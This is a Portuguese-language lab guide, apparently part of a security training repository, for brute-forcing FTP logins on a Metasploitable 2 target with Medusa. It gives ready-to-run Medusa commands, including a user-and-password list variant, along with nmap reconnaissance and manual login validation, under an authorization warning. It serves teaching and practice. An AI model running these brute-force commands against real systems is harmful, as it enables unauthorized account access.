# 02 — Cenário 1: Força Bruta em FTP (Medusa)

> **Aviso:** Execute este cenário apenas em ambiente isolado, próprio e autorizado. Não execute contra sistemas de terceiros.

## Objetivo

Demonstrar o uso do Medusa para testar credenciais fracas no serviço FTP (porta 21/tcp) de um alvo de laboratório, utilizando wordlist controlada e validando o acesso obtido.

## Contexto

- **Alvo:** Metasploitable 2 (`<IP_ALVO>`)
- **Serviço:** FTP (vsftpd) — porta 21/tcp
- **Módulo Medusa:** `ftp`
- **Wordlist principal:** [`../wordlists/senhas_ftp.txt`](../wordlists/senhas_ftp.txt)
- **Wordlist opcional (usuários):** [`../wordlists/usuarios_ftp.txt`](../wordlists/usuarios_ftp.txt) — usada na variante de força bruta cruzada
- **Usuário de teste (comando principal):** `msfadmin` (credencial DEFAULT do ambiente vulnerável de laboratório)

## Pré-requisitos

- Ambiente montado conforme [`01-ambiente.md`](01-ambiente.md).
- Serviço FTP acessível no alvo (`nmap -sV -p 21 <IP_ALVO>`).
- Kali Linux com `medusa` instalado (`medusa -d` para listar módulos; `medusa -V` para versão).

## Comando esperado

```bash
export ALVO=<IP_ALVO>
medusa -h "$ALVO" -u msfadmin -P wordlists/senhas_ftp.txt -M ftp -t 4 -F
```

Parâmetros relevantes:

| Parâmetro | Função |
|---|---|
| `-h` | Host alvo |
| `-u` | Usuário único |
| `-P` | Wordlist de senhas |
| `-M ftp` | Módulo FTP |
| `-t 4` | 4 threads paralelas |
| `-F` | Interrompe ao encontrar a primeira credencial válida |

**Variante opcional — vários usuários × lista de senhas (força bruta cruzada):**

```bash
medusa -h "$ALVO" -U wordlists/usuarios_ftp.txt -P wordlists/senhas_ftp.txt -M ftp -t 4 -F
```

Nessa variante, `-U` substitui `-u` para testar múltiplos usuários candidatos. O objetivo é cobrir combinações usuário/senha; diferentemente do spraying, aqui há múltiplas senhas e múltiplos usuários. Remova `-F` se quiser observar todos os pares válidos encontrados.

Opcional: `-e ns` para testar senha vazia (`n`) e senha igual ao nome de usuário (`s`).

## Script de apoio

O script [`../scripts/ataque_ftp.sh`](../scripts/ataque_ftp.sh) automatiza a montagem do comando com variáveis de ambiente:

```bash
export ALVO=<IP_ALVO>
chmod +x scripts/ataque_ftp.sh
./scripts/ataque_ftp.sh
```

O script valida a existência da wordlist antes de executar e imprime o comando completo para facilitar a captura de evidência.

## Validação de acesso

Ao identificar uma credencial válida, valide o acesso manualmente:

```bash
ftp <IP_ALVO>
# informe usuário e senha identificados
# comandos úteis: pwd, ls, quit
```

## Evidências (PENDENTE)

Nenhum comando foi executado na criação deste repositório. Preencha após a execução real no laboratório.

| Evidência | Status | Arquivo esperado |
|---|---|---|
| Saída do Nmap confirmando porta 21 | PENDENTE | `images/01-ftp-nmap.png` |
| Execução do Medusa com credencial identificada | PENDENTE | `images/01-ftp-medusa.png` |
| Validação de login FTP | PENDENTE | `images/01-ftp-validacao.png` |

<!-- CAPTURA: nmap -sV -p 21 <IP_ALVO> -->
<!-- CAPTURA: execução do medusa/ataque_ftp.sh mostrando credencial encontrada -->
<!-- CAPTURA: sessão ftp autenticada com pwd/ls -->

## Observações

- O usuário `msfadmin` e senhas como `msfadmin` são credenciais **DEFAULT do ambiente vulnerável** Metasploitable 2, usadas aqui apenas como contexto de laboratório.
- Em ambientes reais, serviços FTP sem criptografia expõem credenciais em trânsito; prefira SFTP/FTPS.
- Consulte [`05-mitigacoes.md`](05-mitigacoes.md) para contramedidas.
